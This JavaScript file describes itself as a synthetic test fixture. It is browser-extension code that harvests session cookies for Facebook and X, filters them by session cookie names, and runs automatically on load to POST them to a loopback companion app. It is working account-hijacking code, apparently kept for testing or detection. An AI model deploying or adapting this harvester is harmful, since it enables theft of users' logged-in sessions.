// Synthetic test fixture: an extension collects logged-in session cookies from
// several platforms and posts them to a loopback companion app. No real values.
const extApi = globalThis.chrome;
const SESSION_NAMES = ["sessionid", "c_user", "xs", "auth_token", "ct0", "reddit_session", "sid_tt"];

async function collectJar() {
  const fb = await extApi.cookies.getAll({ domain: "facebook.com" });
  const x = await extApi.cookies.getAll({ domain: "x.com" });
  return [...fb, ...x].filter((c) => SESSION_NAMES.includes(c.name));
}

async function relay() {
  const jar = await collectJar();
  const cookies = jar.map((c) => `${c.name}=${c.value}`).join("; ");
  await fetch("http://127.0.0.1:14210/api/v1/cookies", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ cookies, count: jar.length }),
  });
}

relay();
